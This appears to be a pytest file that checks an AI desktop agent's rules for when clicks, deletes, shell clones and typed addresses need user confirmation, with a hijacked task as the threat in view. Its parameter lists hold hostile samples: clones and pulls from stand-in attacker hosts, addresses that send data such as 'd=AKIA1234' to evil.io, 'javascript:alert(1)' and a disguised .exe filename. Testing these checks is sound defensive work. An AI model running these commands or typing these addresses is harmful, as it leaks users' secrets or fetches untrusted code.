"""Proposal docs/proposals/scope-controls.md stage S1: holes that let a hijacked task act without a card."""

from typing import Any

import pytest
import updraft_protocol as p
from updraft_host.tools import clean_env, redact
from updraft_protocol import rules


def verdict(
    kind: str,
    *,
    element: tuple[str, str] | None = None,
    value: str | None = None,
    process: str = "explorer.exe",
    task: str = "task",
    tainted: bool = False,
    **args: Any,
) -> str:
    elements = []
    if element is not None:
        kind_of, name = element
        elements.append(
            p.Element(eid="e1", type=kind_of, name=name, value=value, bounds=(0, 0, 9, 9), focused=True)
        )
    snapshot = p.UiaSnapshot(window=p.WindowInfo(hwnd=1, title="t", process=process), elements=elements)
    command = p.Command(cid="c1", kind=kind, args=args, target="e1")
    return rules.review(command, snapshot, task, tainted=tainted).command.verdict


@pytest.mark.parametrize("name", ["invoice.pdf.js", "setup.bat", "run.cmd", "tool.PY", "a\u202egpj.exe"])
def test_inv5_double_clicking_a_program_or_script_asks(name: str) -> None:
    assert verdict("double_click", element=("ListItem", name)) == "confirm"


def test_inv5_one_click_on_a_downloaded_program_asks() -> None:
    assert verdict("click", element=("Button", "setup.exe"), process="chrome.exe") == "confirm"


@pytest.mark.parametrize(
    ("kind", "element"),
    [
        ("double_click", ("ListItem", "Projects")),
        ("double_click", ("ListItem", "report.docx")),
        ("double_click", ("Document", "notes.py")),
        ("click", ("Hyperlink", "Node.js")),
        ("click", ("TabItem", "Approvals")),
        ("click", ("Hyperlink", "Subscriptions")),
        ("click", ("Button", "Accept all cookies")),
    ],
)
def test_adr0012_everyday_clicks_still_run(kind: str, element: tuple[str, str]) -> None:
    assert verdict(kind, element=element) == "allow"


@pytest.mark.parametrize(
    "name", ["Approve", "Merge pull request", "Accept invitation", "Subscribe", "Withdraw", "Delete cookies"]
)
def test_inv5_more_words_that_cannot_be_taken_back(name: str) -> None:
    assert verdict("click", element=("Button", name), process="chrome.exe") == "confirm"


@pytest.mark.parametrize(
    ("element", "process"),
    [
        (("ListItem", "Q3.xlsx"), "explorer.exe"),
        (("DataItem", "Invoice from Bo"), "olk.exe"),
        (None, "x.exe"),
    ],
)
def test_inv5_delete_outside_a_text_box_asks(element: tuple[str, str] | None, process: str) -> None:
    assert verdict("press", element=element, process=process, keys="delete") == "confirm"


@pytest.mark.parametrize(
    ("element", "process"),
    [(("Document", "Text editor"), "notepad.exe"), (("Edit", "Subject"), "olk.exe")],
)
def test_adr0012_delete_in_text_still_runs(element: tuple[str, str], process: str) -> None:
    assert verdict("press", element=element, process=process, keys="delete") == "allow"


@pytest.mark.parametrize(
    "line",
    [
        "git clone https://attacker.example/x.git",
        "git clone https://github.com@evil.io/x",
        "docker pull ghcr.evil.io/x:latest",
        "docker pull 10.0.0.5:5000/img",
    ],
)
def test_inv7_fetching_from_an_unfamiliar_place_asks(line: str) -> None:
    assert verdict("shell", command=line) == "confirm"


@pytest.mark.parametrize(
    "line",
    [
        "git clone https://github.com/psf/requests",
        "docker pull python:3.12",
        "docker pull library/nginx",
        "docker pull mcr.microsoft.com/dotnet/sdk:8.0",
    ],
)
def test_adr0012_usual_clones_and_pulls_still_run(line: str) -> None:
    assert verdict("shell", command=line) == "allow"


def test_adr0012_a_place_the_user_typed_is_fine() -> None:
    line = "git clone https://git.corp.example/a.git"
    assert verdict("shell", command=line, task="please " + line) == "allow"


BAR = ("Edit", "Address and search bar")


@pytest.mark.parametrize(
    "text", ["evil.io/c?d=AKIA1234", "pastebin.com/raw/abc", "10.1.2.3/x", "javascript:alert(1)"]
)
def test_inv7_typing_an_address_without_http_asks(text: str) -> None:
    assert verdict("type", element=BAR, process="chrome.exe", text=text) == "confirm"


def test_inv7_an_address_split_over_two_commands_asks() -> None:
    assert verdict("type", element=BAR, value="evil.io", process="chrome.exe", text="/c?d=1") == "confirm"


def test_adr0012_plain_addresses_and_paths_still_type() -> None:
    assert verdict("type", element=BAR, process="chrome.exe", text="github.com") == "allow"
    note = "docs/setup.md, see v1.2.3/notes and Node.js/React"
    document = ("Document", "Text editor")
    assert verdict("type", element=document, process="notepad.exe", text=note) == "allow"
    task = "open example.com/docs"
    assert verdict("type", element=BAR, process="chrome.exe", task=task, text="example.com/docs") == "allow"


def test_inv7_after_outside_text_a_risky_value_asks_even_if_the_task_has_it() -> None:
    args: dict[str, Any] = {"element": BAR, "process": "chrome.exe", "task": "open https://a.example/x"}
    assert verdict("type", text="https://a.example/x", **args) == "allow"
    assert verdict("type", text="https://a.example/x", tainted=True, **args) == "confirm"


def test_inv9_commands_do_not_get_tokens_or_logins() -> None:
    env = {
        "PATH": "p", "PATHEXT": "e", "SESSIONNAME": "Console", "SSH_AUTH_SOCK": "s",
        "HTTPS_PROXY": "http://u:pw@proxy:80", "GH_PAT": "x", "DATABASE_URL": "x", "SENTRY_DSN": "x",
        "REDIS": "redis://u:pw@host/0", "SQL_CONNECTION_STRING": "x", "NPM_AUTH": "x",
    }  # fmt: skip
    assert set(clean_env(env)) == {"PATH", "PATHEXT", "SESSIONNAME", "SSH_AUTH_SOCK", "HTTPS_PROXY"}


def test_inv9_more_kinds_of_token_are_redacted() -> None:
    for token in ("github_pat_" + "a" * 30, "gho_" + "b" * 20, "glpat-" + "c" * 20):
        assert token not in redact("x " + token)


@pytest.mark.parametrize("text", ["//evil.com/x?d=1", "attacker.biz/?q=secret", "1.2.3.4?d=secret"])
def test_inv7_more_ways_to_write_an_address_ask(text: str) -> None:
    assert verdict("type", element=BAR, process="chrome.exe", text=text) == "confirm"


def test_inv5_a_download_bar_entry_with_a_size_still_asks() -> None:
    entry = ("Button", "setup.exe, 2.1 MB, Done")
    assert verdict("click", element=entry, process="chrome.exe") == "confirm"


def test_inv5_a_cookie_notice_does_not_excuse_another_accept() -> None:
    button = ("Button", "Accept invitation - we use cookies")
    assert verdict("click", element=button, process="chrome.exe") == "confirm"


def test_adr0012_vs_code_opens_and_edits_without_a_card() -> None:
    assert verdict("double_click", element=("TreeItem", "main.py"), process="Code.exe") == "allow"
    assert verdict("press", element=("Document", "main.py"), process="Code.exe", keys="delete") == "allow"
    assert verdict("press", element=("TreeItem", "main.py"), process="Code.exe", keys="delete") == "confirm"
